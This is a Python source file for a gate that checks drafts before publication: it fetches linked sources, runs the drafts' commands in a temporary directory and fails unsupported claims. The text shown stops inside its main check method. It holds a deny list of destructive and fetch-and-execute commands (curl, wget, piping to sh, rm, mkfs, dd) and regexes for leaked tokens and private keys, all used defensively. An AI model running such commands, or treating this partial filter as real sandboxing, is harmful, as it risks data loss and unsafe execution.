#!/usr/bin/env python3
"""Outward gate: no post, reply or submission ships without a machine receipt.

Born 2026-12-11 after a red team caught a draft that described a 30-case
boolean decision table as if it were a receipt verifier, claimed a case
the script did not contain, cited outsider re-runs the repository itself
contradicted, and sent readers to clone an unpinned, moving repository
"in a minute".  A checklist a human ticks would have passed that draft.
This gate therefore does the work itself wherever a machine can:

  * fetches every link in the draft, logged out;
  * downloads the pinned code the draft links to, into a clean directory;
  * runs the commands exactly as written in the draft, twice, and
    compares the outputs (cold start + determinism in one move);
  * requires every k/n count in the draft to appear in real run output;
  * checks capability claims ("from the record itself", "verifies the
    signature", "cases include unchecked status" ...) against the actual
    downloaded code;
  * verifies quoted text against fetched primary sources;
  * hard-fails banned claims: all-green, adoption, "is a standard",
    independent validation without a fetched third-party receipt,
    outsider re-runs without receipts, novelty, unpinned clones,
    timing promises the measured run does not meet, placeholders,
    secrets, internal jargon.

Claims first (2026-12-11 research: idnits exit codes, ACM operator
grades, Quarto generated numbers, SLSA/in-toto digest-bound receipts,
GitHub dismiss-stale-approvals, Google mutation testing, IFCN primary
sources): every salient number, URL and commit in the draft must map to
a typed claim in claims.json or the gate FAILs.  Hand-typed claims are
the error source.  Operator grade is an enum -- same-operator /
same-team / external-rerun / independent-implementation -- and wording
that outruns the grade FAILs.  Links need a content fingerprint, not a
bare 200.  The receipt is in-toto shaped and bound to the draft and
claims digests: change one word and it is invalid.  The gate's own
self-test runs a mutation corpus and a historical-incident corpus;
every bad draft must FAIL or the gate does not ship.

Draft kinds.  The default is "runnable": the full suite above.
"correspondence" exists for a letter that discusses fixtures or a runner
without publishing our own count or asking the reader to run anything --
for example, an invitation whose whole point is that the implementer must
NOT look at our code first, where attaching a command would contaminate
the independent reading.  It is not a lighter gate for results: any k/n
count, command or expected-output claim, run claim, executable evidence,
or first-person measured number automatically escalates the draft to the
full runnable suite, whatever the evidence file declares.  In genuine
correspondence, cold start means every link fetched logged-out and
fingerprinted, every quote checked against its primary source, and every
salient number registered as an external / primary-source number that
actually appears in the fetched source it cites.  A number merely
labelled external does not pass.

What a machine cannot judge -- whether a hostile expert would read the
draft as marketing, whether the other party's position is represented
fairly -- still needs a named human red-team record in the evidence
file.  That record can add findings; it can never override a machine
FAIL.

Ten standing classes, each PASS or FAIL, exit non-zero if any FAIL:
  1 outsider_cold_start  2 red_team_claims   3 primary_sources
  4 negative_controls    5 determinism       6 environment
  7 safety               8 regression        9 language
 10 record_completeness

Usage:
  python3 outward_gate.py DRAFT.txt --evidence evidence.json \
      --receipt gate-receipt.json
  python3 outward_gate.py --selftest
  python3 outward_gate.py --init-evidence > evidence.json

Evidence file (only what the machine cannot invent):
  {
    "claims": [{"covers": "30/30", "code_terms": ["revoked"],
                "note": "boolean table, own fixtures"}],
    "quote_sources": ["https://...primary source..."],
    "extra_commands": ["python3 other_check.py"],
    "negative_controls": {"command": "python3 check.py --negative",
                          "expect": "0/12"},
    "third_party_receipts": ["https://..."],
    "human_red_team": {"reviewer": "name", "date": "2026-12-11",
                       "findings": "what was attacked, what changed"}
  }

Safety: the gate runs commands from a draft you are about to publish,
in a clean temporary directory, with a timeout and a stripped
environment.  Only allowlisted command prefixes run; anything else is
a FAIL, not an execution.  Standard library only.
"""
import argparse
import hashlib
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import time
import urllib.request
import urllib.error

CLASSES = [
    "outsider_cold_start", "red_team_claims", "primary_sources",
    "negative_controls", "determinism", "environment", "safety",
    "regression", "language", "record_completeness",
]
ALLOWED_CMD = ("python3 ", "python ", "git clone ", "git checkout ",
               "cd ", "unzip ", "sha256sum ")
FORBIDDEN_CMD = ("rm ", "sudo", "curl", "wget", "| sh", "| bash", "pip install",
                 "chmod", "mkfs", "dd ", "> /", "eval", "exec(", " -c ", " -c\"", " -c'")
COMMAND_CLAIM = re.compile(
    r"(?m)(?:^\s*(?:\$|%)?\s*(?:python3?|git\s+clone|pip\s+install|unzip|"
    r"sha256sum)\b|`[^`]*(?:python3?|git\s+clone)[^`]*`|"
    r"\b(?:run|execute|invoke)\s+(?:the\s+)?(?:command|script|checker|self-?test)\b|"
    r"\bexpected\s+(?:last\s+line|output)\b|\bexit\s+(?:code\s+)?0\b)", re.I)
OWN_MEASUREMENT = re.compile(
    r"\b(?:I|we)\s+(?:have\s+)?(?:measured|ran|tested|executed|scored)\b"
    r"[^.\n]{0,60}\d|\b\d+\s+(?:passed|failed|skipped)\b|"
    r"\b(?:passed|failed|scored)\s+\d|"
    r"\b\d+\s+(?:of\s+\d+\s+)?(?:tests?|checks?)\s+(?:passed|failed|pass|fail)\b", re.I)
SALIENT_NUMBER = re.compile(
    r"\b\d+/\d+\b|\b\d{1,3}(?:,\d{3})+\b|\b\d+(?:\.\d+)?%|"
    r"\b\d+-case\b|\b\d+\s+(?:seconds|cases|commits|files|words)\b")
NEGATION = re.compile(r"\b(not|no|never|without|isn't|aren't|doesn't|don't|"
                      r"cannot|can't|nor|neither|still owed|yet)\b", re.I)


def negated(text, start):
    """True if a negation appears in the 60 chars before the match."""
    window = text[max(0, start - 60):start]
    if re.search(r"\bnot only\b|\bno longer just\b", window, re.I):
        return False
    return bool(NEGATION.search(window))


def find_positive(text, pattern):
    return [m for m in re.finditer(pattern, text, re.I)
            if not negated(text, m.start())]


# Operator-grade wording, precise (2026-12-11, d4 v0.6 false positive):
# "independent" alone is not a grade claim.  Normative text says axes are
# not statistically independent, a rule applies to each worker
# independently, and which state is worse is unsettled independent of
# what is being decided -- none of that says who ran a test.  What fails
# is independent coupled to a result, a run, a verifier or a party:
# independent validation / recompute / result / party, independently
# verified, verified independently, the run was independent.
INDEPENDENT_GRADE = (
    r"\bindependent\s+"
    r"(?:(?:second|external|third-party|fresh|separate|unrelated|own)\s+){0,2}"
    r"(?:validation|verification|implementation|implementer|re-?run|rerun|"
    r"recompute|recomputation|reproduction|results?|run|checks?|checker|"
    r"tests?|testing|review|reviewer|evaluation|evaluator|assessment|"
    r"audit|auditor|receipt|confirmation|party|operator|team|validator|"
    r"verifier)\b"
    r"|\bindependent\s+(?:researcher|person|group|organi[sz]ation|lab|company)\s+"
    r"(?:has\s+|have\s+)?(?:verified|validated|ran|run|tested|checked|"
    r"confirmed|recomputed|implemented|reviewed)\b"
    r"|\bindependently\s+(?:verified|validated|confirmed|recomputed|"
    r"reproduced|run|tested|checked|reviewed|evaluated|audited|implemented)\b"
    r"|\b(?:verified|validated|confirmed|recomputed|reproduced|tested|"
    r"checked|reviewed|evaluated|audited)\s+independently\b"
    r"|\b(?:validation|verification|recompute|recomputation|results?|run|"
    r"implementation|check|test|review|evaluation|receipt)\s+"
    r"(?:(?:was|is|were|are)\s+)?independent\b")

# Bare absence, precise (same incident): the dangerous claim is about
# the world -- no second implementation exists, nobody has ever
# implemented it, nothing like this has been published.  A defined
# state is not that claim: "E-absent records that no evidence exists"
# defines a term, "nothing has been shown about whether it is right"
# describes one record, and "nothing was checked, or denies an
# authority that exists" must not be stitched across clauses into an
# existential claim.  Verbs are therefore named, not \w+, and a
# definition complement in the same sentence is exempt -- a definition
# in the previous sentence exempts nothing.
ABSENCE_PATTERNS = [
    r"\b(?:no|not any)\s+(?:[\w-]+\s+){0,5}?(?:exists?|existed)\b",
    r"\bthere\s+(?:is|are|was|were)\s+no\s+(?:[\w-]+\s+){0,4}?"
    r"(?:implementation|implementer|validator|verifier|checker|bench|"
    r"precedent|receipt)\b",
    r"\b(?:nobody|no one|nothing|no\s+[\w-]+(?:\s+[\w-]+){0,3}?)\s+has\s+"
    r"(?:ever\s+)?(?:implemented|built|published|released|run|verified|"
    r"validated|adopted|produced|shipped|written|proposed|attempted|"
    r"done|achieved)\b",
    r"\bnothing\s+(?:like\s+(?:this|it)\s+)?has\s+(?:ever\s+)?been\s+"
    r"(?:implemented|published|built|released|done|proposed|written|"
    r"attempted)\b",
    r"\bno\s+(?:[\w-]+\s+){0,4}?has\s+(?:ever\s+)?been\s+"
    r"(?:implemented|published|built|released|verified|validated)\b",
    r"\b(?:nobody|no one|nothing)\s+exists?\b",
]
DEFINITION_BEFORE = re.compile(
    r"\b(?:records|means|denotes|is defined as|defined as|state in which|"
    r"term for|label for|definition of)\b[^.\n]{0,40}$", re.I)


def absence_claims(text):
    """World-level bare absence matches, definition complements exempt."""
    out = []
    for pat in ABSENCE_PATTERNS:
        for m in re.finditer(pat, text, re.I):
            sent_start = max(text.rfind(".", 0, m.start()),
                             text.rfind("\n", 0, m.start())) + 1
            if DEFINITION_BEFORE.search(text[sent_start:m.start()]):
                continue
            if not any(m.start() == o.start() and m.end() == o.end()
                       for o in out):
                out.append(m)
    return out


# Placeholders, precise (same incident): a normative rule that lists
# reserved non-identifiers -- ``none``, ``tbd``, ``hitl`` -- is the
# opposite of a placeholder left in a draft.  The exemption is narrow:
# the token must be a code/quoted literal inside a reserved-list or
# identifier-rule sentence, and the word "placeholders" must be the
# reserved values being ruled on.  Bare TBD, ``tbd`` as a draft value,
# and "placeholder link" still fail.
RESERVED_LIST = re.compile(
    r"\b(?:reserved|identifier|identifiers|one of the|"
    r"following (?:values|names|tokens|identifiers)|"
    r"values? (?:are|is) (?:rejected|reserved)|does not conform|"
    r"non-conforming|non-identifiers?)\b", re.I)
PLACEHOLDER_PATTERNS = [r"\bTODO\b", r"\bTBD\b", r"\[insert", r"<[a-z_]+>",
                        r"\bXXX+\b", r"\{\{", r"placeholder"]


def placeholder_hits(text):
    """(pattern, match) for placeholders actually left in the draft."""
    out = []
    for pat in PLACEHOLDER_PATTERNS:
        for m in re.finditer(pat, text, re.I):
            sent_start = max(text.rfind(".", 0, m.start()),
                             text.rfind("\n", 0, m.start())) + 1
            ends = [i for i in (text.find(".", m.end()),
                                text.find("\n", m.end())) if i != -1]
            sentence = text[sent_start:min(ends) if ends else len(text)]
            if pat == "placeholder":
                if re.search(r"\breserved\s+placeholders?\b|"
                             r"\bplaceholders?\s+(?:values?|identifiers?|"
                             r"names?|tokens?)\b[^.\n]{0,60}"
                             r"\b(?:rejected|reserved|must not|does not conform)\b",
                             sentence, re.I):
                    continue
            elif pat in (r"\bTODO\b", r"\bTBD\b", r"\bXXX+\b"):
                before = text[max(0, m.start() - 2):m.start()]
                after = text[m.end():m.end() + 2]
                literal = ("``" in before and "``" in after) or \
                    (before[-1:] in ("`", '"', "'")
                     and after[:1] == before[-1:])
                if literal and RESERVED_LIST.search(sentence):
                    continue
            out.append((pat, m))
    return out


def extract_urls(text):
    urls = re.findall(r"https?://[^\s)>\]\"']+|file://[^\s)>\]\"']+", text)
    return [u.rstrip(".,;") for u in urls]


def extract_commands(text):
    cmds = []
    in_fence = False
    for line in text.splitlines():
        s = line.strip()
        if s.startswith("```"):
            in_fence = not in_fence
            continue
        indented = line.startswith(("  ", "\t", "    "))
        if (in_fence or indented) and s and not s.startswith("#"):
            if s.startswith(("$ ", "% ")):
                s = s[2:]
            if any(s.startswith(p) for p in ALLOWED_CMD) or \
               re.match(r"^(curl|wget|rm|sudo|pip|chmod|bash|sh|eval)\b", s) or \
               (re.match(r"^[a-z][\w.-]*\s", s) and in_fence):
                cmds.append(s)
    # inline `python3 x.py --flag` mentions count only if no block found
    if not cmds:
        cmds = re.findall(r"`((?:python3|git clone)[^`]+)`", text)
    seen, out = set(), []
    for c in cmds:
        if c not in seen:
            seen.add(c); out.append(c)
    return out


def fetch(url, timeout=30):
    req = urllib.request.Request(url, headers={"User-Agent": "outward-gate/1.0"})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return (getattr(r, "status", None) or 200), r.read(4_000_000)


def raw_url(url):
    m = re.match(r"https://github\.com/([^/]+)/([^/]+)/blob/(.+)", url)
    return f"https://raw.githubusercontent.com/{m.group(1)}/{m.group(2)}/{m.group(3)}" if m else url


class Gate:
    def __init__(self, text, evidence=None, allow_file=False):
        self.text = text
        self.ev = evidence or {}
        self.allow_file = allow_file
        self.fail = {c: [] for c in CLASSES}
        self.notes = {c: [] for c in CLASSES}
        self.urls = extract_urls(text)
        self.commands = extract_commands(text)
        self.fetched = {}          # url -> (status, bytes)
        self.code = {}             # filename -> source text
        self.outputs = []          # (label, exit, stdout+stderr, seconds)
        self.counts = sorted(set(re.findall(r"\b\d+/\d+\b", text)))
        self.declared_kind = self.ev.get("draft_kind", "runnable")
        self.effective_kind = self.declared_kind
        self.escalation_reasons = []

    def bad(self, cls, msg):
        self.fail[cls].append(msg)

    def ok(self, cls, msg):
        self.notes[cls].append(msg)

    # ---- machine work -------------------------------------------------
    def fetch_links(self):
        for url in self.urls:
            if url.startswith("file://") and not self.allow_file:
                self.bad("outsider_cold_start", f"file:// link an outsider cannot open: {url}")
                continue
            try:
                status, body = fetch(url)
                self.fetched[url] = (status, body)
                if not (200 <= status < 400):
                    self.bad("outsider_cold_start", f"link {url} -> HTTP {status}")
            except Exception as e:  # dead link is a finding, not a crash
                self.bad("outsider_cold_start", f"link does not fetch logged-out: {url} ({e})")
        # download linked code, pinned bytes, for claim checking + cold start
        for url in self.urls:
            name = url.rstrip("/").split("/")[-1]
            if name.endswith((".py", ".js", ".json", ".md")):
                try:
                    _, body = fetch(raw_url(url))
                    self.code[name] = body.decode("utf-8", "replace")
                except Exception as e:
                    self.bad("outsider_cold_start", f"linked file not downloadable: {url} ({e})")

    def run_in_clean_dir(self, commands, label):
        d = tempfile.mkdtemp(prefix="outward-gate-")
        try:
            for name, src in self.code.items():
                with open(os.path.join(d, name), "w") as f:
                    f.write(src)
            env = {"PATH": os.environ.get("PATH", "/usr/bin:/bin"),
                   "HOME": d, "PYTHONDONTWRITEBYTECODE": "1", "LC_ALL": "C"}
            # Network plumbing is not evidence and not a credential to
            # strip: a checker whose honest design is "download the other
            # party's public pack, do not mirror it" must be able to reach
            # the network the gate itself just fetched the draft's links
            # through.  Stripping the proxy made the clean room fail a
            # draft an outsider would run fine, and pushed authors toward
            # mirroring third-party bytes (2026-12-11 DEUSPROOF).
            for k in ("HTTP_PROXY", "HTTPS_PROXY", "ALL_PROXY", "NO_PROXY",
                      "http_proxy", "https_proxy", "all_proxy", "no_proxy"):
                if os.environ.get(k):
                    env[k] = os.environ[k]
            script = "\n".join(commands)
            t0 = time.time()
            p = subprocess.run(["bash", "-e", "-c", script], cwd=d, env=env,
                               capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=300)
            secs = time.time() - t0
            self.outputs.append((label, p.returncode, p.stdout + p.stderr, round(secs, 2)))
            return p.returncode, p.stdout + p.stderr, secs
        except subprocess.TimeoutExpired:
            self.outputs.append((label, -1, "TIMEOUT", 300))
            return -1, "TIMEOUT", 300
        finally:
            shutil.rmtree(d, ignore_errors=True)

    def all_output(self):
        return "\n".join(o[2] for o in self.outputs)

    def code_text(self):
        return "\n".join(self.code.values())

    # ---- the ten classes ----------------------------------------------
    def check(self):
        t, ev = self.text, self.ev
        self.fetch_links()
        if self.declared_kind not in ("runnable", "correspondence"):
            self.bad("red_team_claims",
                     f"unknown draft_kind {self.declared_kind!r}: only 'runnable' "
                     "and 'correspondence' exist, and neither is chosen by wish")
            self.declared_kind = "runnable"
        if self.declared_kind == "correspondence":
            # The declaration is a claim, and the machine checks it.  Any
            # result or runnable material escalates to the full suite;
            # there is no correspondence-shaped hole to hide a count in.
            if self.counts:
                self.escalation_reasons.append(f"k/n count(s) {self.counts}")
            if self.commands or COMMAND_CLAIM.search(t):
                self.escalation_reasons.append("command / expected-output claim")
            if OWN_MEASUREMENT.search(t):
                self.escalation_reasons.append("first-person measured number")
            if any(c.get("type") == "run" for c in ev.get("claims", [])):
                self.escalation_reasons.append("run claim in claims.json")
            if ev.get("extra_commands") or (ev.get("negative_controls") or {}).get("command"):
                self.escalation_reasons.append("executable evidence commands")
            if self.escalation_reasons:
                self.effective_kind = "runnable"
                self.ok("red_team_claims",
                        "declared correspondence escalated to the full runnable "
                        "suite: " + "; ".join(self.escalation_reasons))
            else:
                self.effective_kind = "correspondence"
        correspondence = self.effective_kind == "correspondence"
        runnable_claim = (not correspondence) and (bool(self.counts) or bool(re.search(
            r"\b(run|rerun|re-run|script|fixture|self-?test|verifier|checker)\b", t, re.I)))

        # 7 safety first: decide what may run at all
        for pat, what in [(r"ghp_[A-Za-z0-9]{20,}|github_pat_\S+", "GitHub token"),
                          (r"sk-[A-Za-z0-9]{20,}", "API key"),
                          (r"-----BEGIN [A-Z ]*PRIVATE KEY", "private key"),
                          (r"\b(password|passwd|secret|token)\s*[:=]\s*\S+", "credential assignment"),
                          (r"~/workspace/|/home/\w+/", "local filesystem path")]:
            if re.search(pat, t):
                self.bad("safety", f"draft contains {what}")
        extra = ev.get("extra_commands", [])
        neg = ev.get("negative_controls", {})
        all_cmds = self.commands + extra + ([neg["command"]] if neg.get("command") else [])
        for c in all_cmds:
            if any(f in c for f in FORBIDDEN_CMD) or not any(c.startswith(p) for p in ALLOWED_CMD):
                self.bad("safety", f"command not allowlisted, will not run: {c!r}")
        safe_cmds = [c for c in self.commands
                     if any(c.startswith(p) for p in ALLOWED_CMD)
                     and not any(f in c for f in FORBIDDEN_CMD)]
        # an unpinned clone is a regression FAIL, not something to execute:
        # running it would measure a moving target and call it evidence
        if any(c.startswith("git clone") for c in safe_cmds) and not any(
                x.startswith("git checkout") and re.search(r"\b[0-9a-f]{7,40}\b", x)
                for x in safe_cmds):
            safe_cmds = [c for c in safe_cmds
                         if not c.startswith(("git clone", "cd "))]

        # 1 outsider cold start: clean dir, commands exactly as written
        run1 = run2 = None
        if runnable_claim and not self.commands:
            self.bad("outsider_cold_start",
                     "draft makes runnable/count claims but gives no command an outsider can run")
        if safe_cmds:
            run1 = self.run_in_clean_dir(safe_cmds, "draft-commands run 1")
            run2 = self.run_in_clean_dir(safe_cmds, "draft-commands run 2")
            if run1[0] != 0:
                self.bad("outsider_cold_start",
                         f"commands as written exit {run1[0]} in a clean directory: "
                         f"{run1[1].strip()[-300:]}")
            else:
                self.ok("outsider_cold_start",
                        f"{len(safe_cmds)} command(s) ran clean, exit 0, {run1[2]:.1f}s")
            for m in re.finditer(r"[Ee]xpected[^:\n]*:\s*[\"'`]?([^\"'`\n]+)", t):
                want = m.group(1).strip().rstrip(".")
                if want and want not in run1[1]:
                    self.bad("outsider_cold_start",
                             f"stated expected output {want!r} not in actual output")
        if extra:
            safe_extra = [c for c in extra if any(c.startswith(p) for p in ALLOWED_CMD)]
            if safe_extra:
                r = self.run_in_clean_dir(safe_extra, "evidence extra commands")
                if r[0] != 0:
                    self.bad("outsider_cold_start", f"evidence extra commands exit {r[0]}")

        # 5 determinism
        if run1 and run2:
            h = lambda s: hashlib.sha256(s.encode()).hexdigest()[:12]
            if run1[1] != run2[1]:
                self.bad("determinism",
                         f"two clean runs differ ({h(run1[1])} vs {h(run2[1])})")
            else:
                self.ok("determinism", f"two clean runs byte-identical ({h(run1[1])})")
        elif runnable_claim:
            self.bad("determinism", "nothing ran twice, determinism unproven")
        elif correspondence:
            self.ok("determinism",
                    "no executable or measured claim to reproduce; links, quotes "
                    "and registered numbers were reconciled against fetched sources")

        # 4 negative controls: executed, not asserted
        claims_neg = bool(find_positive(t, r"negative controls?|always-(pass|allow|accept)"))
        if neg.get("command") and any(neg["command"].startswith(p) for p in ALLOWED_CMD):
            r = self.run_in_clean_dir([neg["command"]], "negative controls")
            want = neg.get("expect", "")
            if want and want not in r[1]:
                self.bad("negative_controls",
                         f"negative-control run does not show {want!r}: {r[1].strip()[-200:]}")
            elif neg.get("expect_exit_nonzero") and r[0] == 0:
                self.bad("negative_controls", "negative control was accepted (exit 0)")
            else:
                self.ok("negative_controls", "negative controls executed by the gate")
        elif claims_neg:
            self.bad("negative_controls",
                     "draft claims negative controls but evidence gives no command "
                     "the gate can execute -- 'in the same repository' is not a control")
        elif self.counts:
            self.bad("negative_controls",
                     "counts are published with no negative control the gate can run")

        # 2 red team: banned claims, capability vs code, claims coverage
        receipts = ev.get("third_party_receipts", [])
        receipt_ok = False
        for u in receipts:
            try:
                s, _ = fetch(u); receipt_ok = receipt_ok or 200 <= s < 400
            except Exception:
                self.bad("red_team_claims", f"third-party receipt does not fetch: {u}")
        banned = [
            (r"all[- ]green", "all-green claim"),
            (r"\b(adopted by|adoption is|evidence of adoption|widely adopted)\b", "adoption claim"),
            (r"\bis (a|the) standard\b|\bstandard for\b", "standard claim for a draft"),
            (r"\bfirst (ever|to|in the)\b|\bthe only\b|\bthe best\b", "novelty/superiority claim"),
            (r"\bproduction[- ]ready\b|\bbattle[- ]tested\b", "maturity claim"),
            (r"\bfully green\b|\ball checks (pass|green)\b|\b100% (pass|green)",
             "all-green claim in other words"),
            (r"\bde facto standard\b|\bindustry standard\b|\bwidely used\b|"
             r"\bexternally validated\b|\bpeer[- ]reviewed\b|\bcertified\b",
             "status claim without a fetched receipt"),
        ]
        for pat, what in banned:
            for m in find_positive(t, pat):
                self.bad("red_team_claims", f"{what}: ...{t[max(0,m.start()-40):m.end()+40]!r}...")
        for pat, what in [
                (r"independent(ly)? (validation|implementation|re-?run|verification|verified)",
                 "independent-validation claim"),
                (r"outsiders? (have |has )?(re-?run|verified|run)", "outsider re-run claim"),
                (r"third[- ]party (verified|validation|re-?run)", "third-party claim")]:
            if find_positive(t, pat) and not receipt_ok:
                self.bad("red_team_claims",
                         f"{what} with no fetched third-party receipt "
                         "(same-operator runs are not independent)")
        code = self.code_text()
        capability = [
            (r"from the record itself|adjudicat\w+ (an? )?(agent )?action from",
             ["open(", "json"], "record-level adjudication"),
            (r"verif\w+ (the |a )?signature|signature verif",
             ["verify"], "signature verification"),
            (r"recomput\w+ (the )?(digest|hash)|digest (check|verification)",
             ["hashlib"], "digest recomputation"),
            (r"pars\w+ (the )?(receipt|record|package)",
             ["json", "parse"], "record parsing"),
            (r"unchecked status|status (was )?never checked|not[- ]checked case",
             ["checked"], "an unchecked-status case"),
            (r"receipt verifier|verifies receipts",
             ["open(", "json"], "a receipt verifier"),
        ]
        for pat, terms, what in capability:
            hits = [m for m in find_positive(t, pat)
                    if not re.search(r"\b(not|no|never|does not|do not|isn't|only a|just a|"
                                     r"would|should|could|must|glad to|turn|future)\b",
                                     t[max(0, m.start()-120):m.start()], re.I)]
            # a claim about a *case in the running material* is the dangerous one;
            # describing a desired profile case is fine if limits are stated
            for m in hits:
                ctx = t[max(0, m.start()-200):m.end()+100]
                if re.search(r"does not (parse|encode|verify|contain)|not a .*verifier|"
                             r"only a .*table|boolean", ctx, re.I):
                    continue
                if code and not any(term in code for term in terms):
                    self.bad("red_team_claims",
                             f"draft claims {what}, downloaded code contains none of {terms}")
                elif not code and runnable_claim:
                    self.bad("red_team_claims",
                             f"draft claims {what} but links no code the gate can inspect")
        claims = ev.get("claims", [])
        covered = " ".join(c.get("covers", "") for c in claims)
        for c in self.counts:
            if c not in covered:
                self.bad("red_team_claims",
                         f"count {c} has no entry in evidence claims (what was run, "
                         "against what, what it does not prove)")
        for c in claims:
            if c.get("type", "run") in ("run", "number", "capability", "status") \
                    and len(c.get("note", "")) < 20:
                self.bad("red_team_claims",
                         f"claim {c.get('covers')!r} has no real note (what was run, "
                         "against what, what it does not prove)")
            for term in c.get("code_terms", []):
                if code and term not in code:
                    self.bad("red_team_claims",
                             f"claim {c.get('covers')!r} requires code term {term!r}, absent")
        # claims first: nothing salient may be hand-typed and unregistered
        GRADES = ["same-operator", "same-team", "external-rerun",
                  "independent-implementation"]
        TYPES = {"run", "link", "quote", "thread", "capability", "status",
                 "absence", "opinion", "number"}
        registered = set()
        link_claims = {}
        for c in claims:
            if c.get("type", "run") not in TYPES:
                self.bad("red_team_claims", f"unknown claim type {c.get('type')!r}")
            for k in ("covers", "value", "commit", "date", "url"):
                if c.get(k):
                    registered.add(str(c[k]))
            registered.update(str(x) for x in c.get("registers", []))
            if c.get("type") == "link" and c.get("url"):
                link_claims[c["url"]] = c
            if c.get("type", "run") == "run" and c.get("covers"):
                g = c.get("operator_grade")
                if g not in GRADES:
                    self.bad("red_team_claims",
                             f"run claim {c.get('covers')!r} operator_grade {g!r} "
                             f"not in {GRADES}")
                elif g in ("same-operator", "same-team") and find_positive(
                        # grade context only (INDEPENDENT_GRADE): a signature
                        # "Independent researcher", statistically independent
                        # axes and "applies to each independently" are not
                        # claims about who ran the test; independent
                        # validation / recompute / result / party still fail
                        t,
                        INDEPENDENT_GRADE +
                        r"|external(ly)? (re-?run|verified|validation)|"
                        r"outsiders? (have |has )?(re-?run|verified)"):
                    self.bad("red_team_claims",
                             f"wording outruns operator grade {g}: same hands "
                             "are not an external or independent result")
                elif g in ("external-rerun", "independent-implementation") and not receipt_ok:
                    self.bad("red_team_claims",
                             f"operator grade {g} claimed with no fetched third-party receipt")
        salient = set(SALIENT_NUMBER.findall(t))
        for n in sorted(salient):
            if n not in registered and not any(n in r for r in registered):
                self.bad("red_team_claims",
                         f"unregistered number {n!r}: every number maps to a typed "
                         "claim in claims.json, hand-typed numbers do not ship")
        if correspondence:
            for n in sorted(salient):
                holders = [c for c in claims
                           if n in [str(c.get(k, "")) for k in ("covers", "value")]
                           or n in [str(x) for x in c.get("registers", [])]]
                if not holders:
                    continue  # unregistered-number FAIL above already names it
                c = holders[0]
                src = c.get("source_url", "")
                if c.get("provenance") not in ("external", "primary-source") or not src:
                    self.bad("red_team_claims",
                             f"correspondence number {n!r} is not an external / "
                             "primary-source claim with a source_url; our own "
                             "numbers belong in a runnable draft, run by the gate")
                    continue
                if src.startswith("file://") and not self.allow_file:
                    self.bad("red_team_claims", f"number {n!r} cites a local file: {src}")
                    continue
                try:
                    _, body = fetch(src)
                    body = body.decode("utf-8", "replace")
                except Exception as e:
                    self.bad("primary_sources",
                             f"source for number {n!r} does not fetch: {src} ({e})")
                    continue
                plain = re.sub(r"<[^>]+>", " ", body)
                if n not in plain and n.replace(",", "") not in plain.replace(",", ""):
                    self.bad("primary_sources",
                             f"number {n!r} labelled external but does not appear "
                             f"in its cited source {src} -- a label is not provenance")
        for h in sorted(set(re.findall(r"\b[0-9a-f]{40}\b", t))):
            if h not in registered and not any(h in u for u in self.urls):
                self.bad("red_team_claims",
                         f"unregistered commit {h[:12]}...: commits are claims too")
        for u in self.urls:
            lc = link_claims.get(u)
            if not lc:
                self.bad("red_team_claims",
                         f"unregistered URL {u}: links are claims with a fingerprint")
            elif not lc.get("fingerprint"):
                self.bad("outsider_cold_start", f"link claim for {u} has no fingerprint")
            else:
                name = u.rstrip("/").split("/")[-1]
                body = self.code.get(name) or self.fetched.get(u, (0, b""))[1].decode("utf-8", "replace")
                if lc["fingerprint"] not in body:
                    self.bad("outsider_cold_start",
                             f"link {u} fetches but fingerprint {lc['fingerprint']!r} "
                             "is not in it -- a bare 200 is not the page you meant")
        for m in absence_claims(t):
            ctx = t[max(0, m.start()-80):m.end()+80]
            if not re.search(r"\b(search|retrieval|within|scope|found|public)\b|yet in", ctx, re.I):
                self.bad("red_team_claims",
                         f"bare absence claim {m.group(0)!r}: only 'not found within "
                         "a stated search scope' is allowed")
        if self.counts or correspondence:
            lim = ev.get("limits", "")
            if not lim or lim not in t:
                self.bad("record_completeness",
                         "honest limits are a required field and must appear verbatim "
                         "in the draft, not a virtue")
        hr = ev.get("human_red_team", {})
        if not (hr.get("reviewer") and hr.get("date") and hr.get("findings")):
            self.bad("red_team_claims",
                     "no named human red-team record (reviewer/date/findings); "
                     "machine checks do not replace a hostile reader")

        # 3 primary sources: quotes must exist in fetched sources
        sources = ""
        for u in ev.get("quote_sources", []):
            try:
                _, b = fetch(u); sources += b.decode("utf-8", "replace") + "\n"
            except Exception as e:
                self.bad("primary_sources", f"quote source does not fetch: {u} ({e})")
        norm = lambda s: re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", s)).strip().lower()
        for line in t.splitlines():
            if re.match(r"\s*[Ee]xpected", line):
                continue
            for q in re.findall(r'"([^"]{30,})"', line):
                if norm(q) not in norm(sources):
                    self.bad("primary_sources",
                             f"quoted text not found in any fetched primary source: {q[:80]!r}...")

        if correspondence and not self.fail["outsider_cold_start"] \
                and not self.fail["primary_sources"]:
            self.ok("outsider_cold_start",
                    f"correspondence cold start: {len(self.urls)} link(s) fetched "
                    "logged-out and fingerprinted, quotes and salient numbers "
                    "reconciled against primary sources, no runnable claim made")
        # 6 environment / 10 record completeness: counts carry their context
        if self.counts:
            if not re.search(r"\b[0-9a-f]{7,40}\b", t):
                self.bad("record_completeness", "counts with no commit")
            if not re.search(r"\b(Linux|Windows|macOS|Darwin)\b", t):
                self.bad("environment", "counts with no platform")
            if not re.search(r"\b20\d\d-\d\d-\d\d\b", t):
                self.bad("record_completeness", "counts with no measurement date")
            if re.search(r"python3?\b", t) and not re.search(r"Python 3\.\d+", t):
                self.bad("environment", "Python run with no Python version")
            out = self.all_output()
            for c in self.counts:
                if c not in out:
                    self.bad("record_completeness",
                             f"count {c} appears in no run output the gate produced")
        for pat in sorted({p for p, _ in placeholder_hits(t)}):
            self.bad("record_completeness", f"placeholder left in draft: {pat}")
        if self.counts and not re.search(r"[Ee]xpected[^:\n]{0,40}:", t):
            self.bad("outsider_cold_start",
                     "counts published but the draft never tells the reader "
                     "what output to expect")
        py_code = [n for n in self.code if n.endswith(".py")]
        if py_code and safe_cmds and not any(n in c for c in safe_cmds for n in py_code):
            self.bad("outsider_cold_start",
                     f"commands never run the linked code {py_code} -- "
                     "output from something else is not evidence")
        if neg.get("command") and py_code and not any(n in neg["command"] for n in py_code):
            self.bad("negative_controls",
                     "negative-control command does not run the linked code")
        if self.counts:
            for u in self.urls:
                if u.startswith("https://github.com/") and u.endswith(".py") \
                        and not re.search(r"/[0-9a-f]{40}/", u):
                    self.bad("regression", f"code link not pinned to a full commit: {u}")
        if runnable_claim and not self.urls:
            self.bad("record_completeness", "runnable claims with no public link")

